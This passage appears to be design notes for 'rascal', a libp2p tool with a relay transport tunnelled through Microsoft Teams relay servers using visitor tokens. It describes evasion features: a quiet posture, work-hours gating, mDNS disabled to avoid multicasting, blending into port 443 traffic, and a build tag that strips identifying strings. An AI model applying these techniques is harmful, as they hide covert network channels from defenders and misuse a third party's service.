overlay transport can read a key off the connection because there the address
*is* the key; a relayed address is allocated by the relay and says nothing about
who answers on it.

Four carriers (`-rly-signal`): `mesh` (an existing libp2p stream — needs a path
already), `site` (trusted-site channel), `poll` (HTTPS polling), `log` (local
message log, **inbound only**). The flag layer refuses a channel the kit's other
flags show it does not have **before** an allocation is taken — an allocation
taken and abandoned over a typo is the one failure mode this transport cannot
make quiet.

### Allocation lifetime

| posture | behaviour |
|---|---|
| `burst` (default) | one allocation per pairing, released after `-rly-idle` (2m default) with no traffic. **The quiet posture** |
| `persistent` | holds one, retakes it when it lapses; registers and listens, so the relayed address is dialable |

The credential's stated `expires` is 604 800 s (7 days). **The longest allocation
this transport has been measured holding is 90 seconds** — at the ceiling it
re-fetches, re-allocates and re-signals, and the gap while it does is
unreachability, not a solved problem.

`-work-hours` gates **continuously**: the allocation is released as the window
closes and retaken when it reopens. `-rly-anytime` skips the gate and says so in
the log.

### Discovery

mDNS is off for **both** relay modes (`rascal/transport_flags.go`,
`startsMDNS`) — a relay node reached through a rendezvous a third party cannot
read has no business multicasting itself to the segment. DHT discovery is a
startup error for **`rly` only** (`pkg/node/rly.go:102`): the DHT cannot reach a
peer whose only address is a relay allocation. `rly+tcp` keeps its TCP leg and
the DHT can run over it.

### `-tls-mimic` is refused

`pkg/node/rly.go:100-101`: the mimic takes the whole transport set and cannot
carry the relay, and the relay already rides 443 to a Microsoft host — there is
nothing for a TLS fingerprint to blend *into* that it is not already inside.

### What the build tag withholds

Four strings — `relay.teams.microsoft.com`, `authz/visitor`, `trap-exp`,
`X-Skypetoken` — plus two entire packages (`pkg/rlyback`, `pkg/rlycreds`). It
withholds **no dependency**: `go list -deps ./rascal` links **76** pion packages
with or without the tag, pulled in by go-libp2p's default transports, and the
measured size delta is **0.21 MiB**. See `scripts/check-profiles.sh` §4c/§5b/§7b
and `pkg/rlymesh/artefact_test.go`.
